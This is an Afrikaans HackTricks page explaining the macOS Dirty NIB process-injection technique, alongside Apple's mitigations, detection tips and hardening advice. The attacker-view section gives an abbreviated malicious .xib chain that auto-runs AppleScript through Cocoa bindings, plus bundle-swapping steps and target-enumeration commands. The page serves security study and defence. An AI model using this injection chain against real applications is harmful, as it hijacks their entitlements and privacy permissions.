# <span class="translation-source-anchor" id="macos-dirty-nib"></span>macOS-NIB met ongestoorde veranderinge

{{#include ../../../banners/hacktricks-training.md}}

Dirty NIB verwys na die misbruik van Interface Builder-lêers (.xib/.nib) binne ’n ondertekende macOS-programbundel om aanvallerbeheerde logika binne die teikenproses uit te voer en sodoende sy aansprake en TCC-toestemmings te erf. Hierdie tegniek is oorspronklik deur xpn (MDSec) gedokumenteer en later deur Sector7 veralgemeen en aansienlik uitgebrei, wat ook Apple se versagtingsmaatreëls in macOS 13 Ventura en macOS 14 Sonoma bespreek het.<sup>[[1]](#references)[[2]](#references)</sup> Raadpleeg die verwysings aan die einde vir agtergrond en diepgaande ontledings.

> Kortliks
> • Voor macOS 13 Ventura: Die vervanging van ’n bundel se MainMenu.nib (of ’n ander nib wat tydens opstart gelaai word) kon betroubaar prosesinspuiting en dikwels voorregte-eskalasie bewerkstellig.  
> • Sedert macOS 13 (Ventura), met verbeterings in macOS 14 (Sonoma): diepgaande verifikasie met eerste bekendstelling, bundelbeskerming, Launch Constraints en die nuwe TCC-toestemming “App Management” voorkom grootliks dat onverwante programme nib-lêers ná bekendstelling peuter. Aanvalle kan steeds in nistoestande haalbaar wees (bv. nutsgoed van dieselfde ontwikkelaar wat sy eie programme wysig, of terminale wat die gebruiker App Management/Full Disk Access toegestaan het).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>Wat is NIB/XIB-lêers

Nib-lêers (kort vir NeXT Interface Builder) is geserialiseerde UI-objekgrafieke wat deur AppKit-programme gebruik word. Moderne Xcode stoor redigeerbare XML-.xib-lêers wat tydens bou na .nib saamgestel word. ’n Tipiese program laai sy hoofgebruikerskoppelvlak via `NSApplicationMain()`, wat die `NSMainNibFile`-sleutel uit die program se Info.plist lees en die objekgrafiek tydens looptyd instansieer.

Belangrike punte wat die aanval moontlik maak:
- NIB-laai instansieer willekeurige Objective-C-klasse sonder dat hulle aan NSSecureCoding hoef te voldoen (Apple se nib-laaier val terug op `init`/`initWithFrame:` wanneer `initWithCoder:` nie beskikbaar is nie).
- Cocoa Bindings kan misbruik word om metodes aan te roep wanneer nibs geïnstansieer word, insluitend aaneengeskakelde aanroepe wat geen gebruikersinteraksie vereis nie.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Dirty NIB-inspuitingsproses (aanvaller se perspektief)

Die klassieke vloei voor Ventura:
1) Skep ’n kwaadwillige .xib
- Voeg ’n `NSAppleScript`-objek by (of ander “gadget”-klasse soos `NSTask`).
- Voeg ’n `NSTextField` by waarvan die titel die loonvrag bevat (bv. AppleScript of opdragargumente).
- Voeg een of meer `NSMenuItem`-objekte by wat via bindings gekoppel is om metodes op die teikenobjek aan te roep.

2) Outomatiese sneller sonder gebruikersklikke
- Gebruik bindings om ’n kieslysitem se teiken/selektor in te stel en roep dan die private `_corePerformAction`-metode aan sodat die aksie outomaties afgaan wanneer die nib laai. Dit skakel die behoefte uit dat ’n gebruiker ’n knoppie moet klik.

Minimale voorbeeld van ’n outomatiese snellerketting binne ’n .xib (verkort vir duidelikheid):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
Dit bewerkstellig die uitvoering van arbitrêre AppleScript in die teikenproses wanneer die nib laai.<sup>[[1]](#references)</sup> Gevorderde kettings kan:
- Instansieer arbitrêre AppKit-klasse (bv. `NSTask`) en roep metodes sonder argumente soos `-launch` aan.
- Roep arbitrêre selectors met objekargumente aan via die bindingstruuk hierbo.
- Laai AppleScriptObjC.framework om ’n brug na Objective-C te skep en selfs geselekteerde C-API’s aan te roep.
- Op ouer stelsels wat steeds Python.framework insluit, skep ’n brug na Python en gebruik dan `ctypes` om arbitrêre C-funksies aan te roep (Sector7 se navorsing).<sup>[[2]](#references)</sup>

3) Vervang die program se nib
- Kopieer target.app na ’n skryfbare ligging, vervang byvoorbeeld `Contents/Resources/MainMenu.nib` met die kwaadwillige nib en laat target.app loop. Voor Ventura het daaropvolgende weergawes, ná ’n eenmalige Gatekeeper-beoordeling, slegs oppervlakkige handtekeningkontroles uitgevoer, en daarom is nie-uitvoerbare hulpbronne (soos .nib) nie weer gevalideer nie.

Voorbeeld van ’n AppleScript-loods vir ’n sigbare toets:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>Moderne macOS-beskermings (Ventura/Monterey/Sonoma/Sequoia)

Apple het verskeie stelselwye versagtingsmaatreëls ingestel wat die lewensvatbaarheid van Dirty NIB in moderne macOS drasties verminder:<sup>[[2]](#references)</sup>
- Diep verifikasie by eerste bekendstelling en bondelbeskerming (macOS 13 Ventura)
  - Wanneer enige program die eerste keer uitgevoer word (hetsy in kwarantyn of nie), dek ’n diep handtekeningkontrole al die bondel se hulpbronne. Daarna word die bondel beskerm: slegs programme van dieselfde ontwikkelaar (of wat uitdruklik deur die program toegelaat word) mag die inhoud daarvan wysig. Ander programme moet die nuwe TCC-toestemming “Programbestuur” hê om na ’n ander program se bondel te skryf.
- Bekendstellingsbeperkings (macOS 13 Ventura)
  - Stelsel-/Apple-programme kan nie eldersheen gekopieer en van daar af bekendgestel word nie; dit beëindig die benadering “kopieer na /tmp, wysig, voer uit” vir OS-programme.
- Verbeterings in macOS 14 Sonoma
  - Apple het Programbestuur versterk en bekende omseilings (bv. CVE-2023-40450) wat deur Sector7 aangemeld is, reggestel. Python.framework is vroeër verwyder (macOS 12.3), wat sommige kettings vir voorregverhoging verbreek het.
- Veranderinge aan Gatekeeper/kwarantyn
  - Vir ’n breër bespreking van Gatekeeper, herkoms en beoordelingsveranderinge wat hierdie tegniek beïnvloed het, sien die bladsy waarna hieronder verwys word.

> Praktiese gevolg
> • Op Ventura+ kan jy gewoonlik nie ’n derdeparty-program se .nib wysig nie, tensy jou proses Programbestuur het of met dieselfde Team ID as die teiken onderteken is (bv. ontwikkelaarnutsgoed).  
> • As jy Programbestuur of Volledige Skyftoegang aan doppe/terminale verleen, word hierdie aanvalsvlak in effek weer oopgestel vir enigiets wat kode binne daardie terminaal se konteks kan uitvoer.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>Hantering van bekendstellingsbeperkings

Bekendstellingsbeperkings verhinder dat baie Apple-programme vanaf nie-verstekliggings uitgevoer word, vanaf Ventura. As jy op werkvloeie van voor Ventura staatgemaak het, soos om ’n Apple-program na ’n tydelike gids te kopieer, `MainMenu.nib` te wysig en dit te begin, sal dit waarskynlik op >= 13.0 misluk.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>Teikens en nibs opspoor (nuttig vir navorsing / ouer stelsels)

- Vind programme waarvan die UI deur nibs aangedryf word:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- Vind kandidaat-nib-hulpbronne binne ’n bondel:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- Valideer kodehandtekeninge deeglik (sal misluk as jy hulpbronne gemanipuleer het en nie weer onderteken het nie):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> Let wel: Op moderne macOS sal bondelbeskerming/TCC jou ook blokkeer wanneer jy sonder die nodige magtiging na ’n ander toepassing se bondel probeer skryf.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>Wenke vir opsporing en DFIR

- Monitering van lêerintegriteit op bondelhulpbronne
  - Let op veranderinge aan mtime/ctime van `Contents/Resources/*.nib` en ander nie-uitvoerbare hulpbronne in geïnstalleerde programme.
- Eenvormige logs en prosesgedrag
  - Monitor vir onverwagte AppleScript-uitvoering binne GUI-programme en vir prosesse wat AppleScriptObjC of Python.framework laai. Voorbeeld:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- Proaktiewe assesserings
  - Voer gereeld `codesign --verify --deep` oor kritieke programme uit om te verseker dat hulpbronne ongeskonde bly.
- Voorregkonteks
  - Oudit wie/wat TCC-“App Management” of volledige skyftoegang het (veral terminale en bestuursagente). Deur dit uit algemene-doel-skulpe te verwyder, voorkom jy dat Dirty NIB-agtige manipulasie maklik weer geaktiveer word.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>Verdedigende verharding (ontwikkelaars en verdedigers)

- Verkies programmatiese UI, of beperk wat vanuit nibs geïnstansieer word. Vermy die insluiting van kragtige klasse (bv. `NSTask`) in nib-grafieke, en vermy bindings wat selektors op arbitrêre objekte indirek aanroep.
- Gebruik die verharde looptydomgewing met Biblioteekvalidering (reeds standaard vir moderne programme). Hoewel dit nie nib-inspuiting op sigself keer nie, blokkeer dit maklike laai van inheemse kode en dwing dit aanvallers om slegs skrifgebaseerde loonvragte te gebruik.
- Moenie breë App Management-toestemmings in algemene-doel-nutsmiddels aanvra of daarvan afhanklik wees nie. As MDM App Management vereis, skei daardie konteks van gebruikergedrewe skulpe.
- Verifieer gereeld jou programbondel se integriteit en laat jou opdateringsmeganismes bondelhulpbronne self herstel.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>Verwante leesstof op HackTricks

Kom meer te wete oor Gatekeeper, kwarantyn- en herkomsveranderinge wat hierdie tegniek beïnvloed:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [xpn – DirtyNIB (oorspronklike uiteensetting met Pages-voorbeeld)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – Bringing process injection into view(s): exploiting all macOS apps using nib files (5 April 2024)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
